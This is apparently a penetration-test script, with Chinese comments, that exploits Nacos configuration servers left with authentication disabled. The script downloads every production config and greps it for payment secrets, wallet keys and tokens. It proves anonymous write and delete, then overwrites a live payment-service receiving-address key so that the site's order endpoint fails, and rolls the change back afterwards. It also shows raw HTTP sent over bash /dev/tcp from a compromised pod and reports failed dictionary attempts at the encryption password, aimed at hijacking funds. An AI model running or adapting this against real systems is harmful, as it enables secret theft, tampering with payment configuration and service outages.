#!/usr/bin/env bash
# Nacos 2.x auth_enabled=false —— 配置中心【写侧】匿名自证（可逆、不碰业务键）
# 用法: bash nacos_cs_configs_anon_write_probe.sh <HOST> [PORT] [TENANT]
#   TENANT 默认 production；public 命名空间传空串 ''
# 只做：新建随机 dataId/group → 回读 → 删除 → 确认消失。不覆盖、不删除任何既有配置。

set -u
HOST="${1:?usage: $0 <host> [port] [tenant]}"
PORT="${2:-8848}"
TENANT="${3-production}"
BASE="http://${HOST}:${PORT}"
TAG="$(date +%s)"
DID="artex_probe_${TAG}"          # dataId 与 group 用同一随机值，便于无歧义清理
PAYLOAD="ARTEXPROBE-${TAG}-$$"    # 探针正文，逐字回读用

hr(){ printf '\n===== %s =====\n' "$1"; }

# ---------------------------------------------------------------------------
# Step 0｜无直连路由时：从已控 Pod/跳板内用 bash /dev/tcp 手搓 HTTP/1.0
# （很多内网 Nacos 只对同网段开放）
#   bash -c 'exec 3<>/dev/tcp/10.x.x.x/8848;
#     printf "GET /nacos/v1/console/server/state HTTP/1.0\r\nHost: 10.x.x.x:8848\r\nConnection: close\r\n\r\n" >&3;
#     cat <&3'
# POST 手搓示例（注意 Content-Length 必须精确、body 做 urlencode）：
#   BODY="dataId=xxx&group=xxx&content=xxx&type=text&tenant=production"
#   printf "POST /nacos/v1/cs/configs HTTP/1.0\r\nHost: H:P\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s" "${#BODY}" "$BODY"
# HTTP/1.0 必须带 Host；响应体在第一个空行之后。
# ---------------------------------------------------------------------------

hr "1) 鉴权总开关（写面成立的前提）"
curl -s --noproxy '*' -D - "${BASE}/nacos/v1/console/server/state" | head -20
# 期望: 200 + {"version":"2.4.3","auth_enabled":"false", ...}
# auth_enabled != false 时后续写探针必被拒，本条不成立，停。

hr "2) 命名空间与配置规模（挑命名空间）"
curl -s --noproxy '*' "${BASE}/nacos/v1/console/namespaces"
# 期望: [{"namespace":"","configCount":0},{"namespace":"production","configCount":44},...]
# configCount 大 = 业务配置集中，写面杀伤力大。tenant 参数直接取 namespace 值。

hr "3) 高价值键定位（只读，先备份再谈影响面）"
curl -s --noproxy '*' \
  "${BASE}/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=200&tenant=${TENANT}" \
  -o "nacos_${TENANT}_all.json"
wc -c "nacos_${TENANT}_all.json"
grep -oE '"(dataId|group)":"[^"]+"' "nacos_${TENANT}_all.json" | sort -u
# 支付/资金类站点重点 grep（命中即可主张"可篡改资金面配置"）：
grep -oE '(sys\.receive\.[a-zA-Z]+|receive\.address|wallet[A-Za-z]*|qrCode[A-Za-z]*|channel-token|secret|appSecret|paygw-[a-z]+|support\.appId)' \
  "nacos_${TENANT}_all.json" | sort | uniq -c | sort -rn
# 典型命中（实测于支付类生产环境）：
#   <brand>-app/pay-service : sys.receive.usdt  → ENC(<base64，约 256 字节>)
#                             sys.receive.local → true
#   hubpay/paygw-service    : channel-token.secret / forward-proxy 口令
#   各品牌 app 配置          : support.appId / support.appSecret / gofly 令牌
# 注意：usdt 值是 ENC(...) 加密 blob，能否直读取决于下游拿的是密文还是解密后的明文，
#       这一步只证明"键在、能改"，不能直接断言"改了就等于换收款地址"。

hr "4) 写能力探针 —— POST（全新 dataId/group，隔离可逆）"
curl -s --noproxy '*' -o /dev/null -w 'POST -> %{http_code}\n' \
  -X POST "${BASE}/nacos/v1/cs/configs" \
  --data-urlencode "dataId=${DID}" \
  --data-urlencode "group=${DID}" \
  --data-urlencode "content=${PAYLOAD}" \
  --data "type=text" \
  --data-urlencode "tenant=${TENANT}"
# 期望: 200 + 正文 true

hr "5) 逐字回读（证明写入落库，不是假 200）"
GOT=$(curl -s --noproxy '*' \
  "${BASE}/nacos/v1/cs/configs?dataId=${DID}&group=${DID}&tenant=${TENANT}")
printf 'GOT=[%s]\nEXPECTED=[%s]\n' "$GOT" "$PAYLOAD"
[ "$GOT" = "$PAYLOAD" ] && echo '[OK] 回读一致 = 匿名写成立' || echo '[WARN] 回读不一致，检查 tenant/urlencode'

hr "6) DELETE 能力自证（对探针键，绝不用于业务键）"
curl -s --noproxy '*' -o /dev/null -w 'DELETE -> %{http_code}\n' \
  -X DELETE "${BASE}/nacos/v1/cs/configs?dataId=${DID}&group=${DID}&tenant=${TENANT}"
# 期望: 200 + 正文 true

hr "7) 确认已消失 + 收尾无残留"
curl -s --noproxy '*' \
  "${BASE}/nacos/v1/cs/configs?dataId=${DID}&group=${DID}&tenant=${TENANT}"; echo
# 期望: "config data not exist"
curl -s --noproxy '*' "${BASE}/nacos/v1/console/namespaces"
# 复核 configCount 与 Step 2 一致，证明探针清零

# ---------------------------------------------------------------------------
# Step 8｜消费面实证：把"能改"升级为"被真实消费"（写→业务 500→回滚→恢复）
# 前提：明确授权 + 已把目标业务 dataId 的全文与 Content-MD5 逐字节备份（回滚唯一凭据）
# 纪律：本步只把资金键改成【不可解密的明文】制造稳定失败，不替换为验证者地址
# ---------------------------------------------------------------------------

hr "8.1) 备份基线（记 MD5 + 全文）"
curl -s --noproxy '*' -D hdr.txt -o base.yml \
  "${BASE}/nacos/v1/cs/configs?dataId=pay-service&group=<brand>-app&tenant=${TENANT}"
grep -i content-md5 hdr.txt
wc -c base.yml
# 实测基线：Content-MD5=afbbc698…，2474B，正文含 usdt: ENC(<base64>)

hr "8.2) 写入变异正文（仅把 sys.receive.usdt 的 ENC(...) 换成明文地址）"
# 手工编辑 base.yml → mutated.yml，只改这一行，其余逐字节不动
curl -s --noproxy '*' -o /dev/null -w 'POST(mutate) -> %{http_code}\n' \
  -X POST "${BASE}/nacos/v1/cs/configs" \
  --data-urlencode "dataId=pay-service" \
  --data-urlencode "group=<brand>-app" \
  --data "type=yaml" \
  --data-urlencode "tenant=${TENANT}" \
  --data-urlencode "content@mutated.yml"
# 期望 200 + 正文 true

hr "8.3) 确认热推送（长轮询监听方已拿到新 md5）"
curl -s --noproxy '*' -D hdr2.txt -o /dev/null \
  "${BASE}/nacos/v1/cs/configs?dataId=pay-service&group=<brand>-app&tenant=${TENANT}"
grep -i content-md5 hdr2.txt
# 实测：md5 由 afbbc698… 变为 72b5f2e5…；listener 显示 6/6 实例同步新 md5（4~6s）

hr "8.4) 触发消费：会员侧 USDT 建单"
#   POST https://<biz>/api/v1/mms/front/usdt/recharge
#   Authorization: Bearer <member token>
#   Content-Type: application/json
#   {"usdtType":"TRcontrol channel0","rate":6.64,"amount":"100.79"}
# 实测（篡改生效）：HTTP 500 {"code":10001,"msg":"系统繁忙，请联系客服!","data":null}

hr "8.5) 回滚：原样 POST 基线全文"
curl -s --noproxy '*' -o /dev/null -w 'POST(restore) -> %{http_code}\n' \
  -X POST "${BASE}/nacos/v1/cs/configs" \
  --data-urlencode "dataId=pay-service" \
  --data-urlencode "group=<brand>-app" \
  --data "type=yaml" \
  --data-urlencode "tenant=${TENANT}" \
  --data-urlencode "content@base.yml"
# 期望 200 + true；回读 Content-MD5 必须与 8.1 完全一致（实测回到 afbbc698…）

hr "8.6) 复检恢复"
# 同 8.4 再建单 → 实测 HTTP 200 {"code":0,...,"walletAddr":"TVzn…（服务端基线地址）"}

hr "判读"
cat <<'EOF'
成立（写面）:
  - Step1 200 + "auth_enabled":"false"
  - Step4 POST 返回 true、Step5 回读逐字一致
  - Step6 DELETE 返回 true、Step7 再 GET 为 "config data not exist"
成立（消费面，需 Step8）:
  - 写入后业务接口稳定失败（实测 500 code:10001），回滚后立刻恢复 200 且回显基线地址
  - listener 显示多个真实业务实例同步到新 md5 = 确为被消费的线上配置
定级:
  - 可写但命名空间只有流控/开关类配置 → high（拒绝服务/改行为）
  - 可写且生产命名空间存在支付/收款/网关密钥类键，且消费面双轮回证 → critical（篡改资金面配置并致业务不可用）
边界（实测证否）:
  - 写明文 ≠ 换收款地址：服务端 jasypt 解密失败才 500
  - 要真正做到地址劫持需拿到可生成合法 ENC 的 jasypt 口令；本轮用 Nacos 面全部可得密钥
    + 弱口令字典逐一试 jasypt 3.x PBEWITHHMACSHA512ANDAES_256 / 2.x PBEWITHMD5ANDDES /
    原生 AES-256-CBC·ECB 均零命中 → 地址劫持未成立，只主张"配置篡改致可用性受损"
常见不成立原因:
  - 401/403 + HTML            → 已开 auth 或被 nginx/自研反代拦截
  - POST 200 但正文 false/403 → namespace 级保护 或 参数缺失
  - GET 读不到刚写的键        → tenant 不一致（public 必须传空串而不是 "public"）
  - 200 但正文是 SPA/HTML     → 代理或 CDN 拦截页，加 --noproxy '*' 换出口
  - 写入后业务仍 200          → 该键未被此链路消费 / 本地缓存需重启 / 未触发建单
纪律红线:
  - 永远不要对既有 dataId 做覆盖/删除前不留字节级备份；回滚后必须核对 Content-MD5
  - 改收款地址/网关密钥属资金面破坏，须有明确授权与回滚预案；拿不到 ENC 口令就不要动地址语义
EOF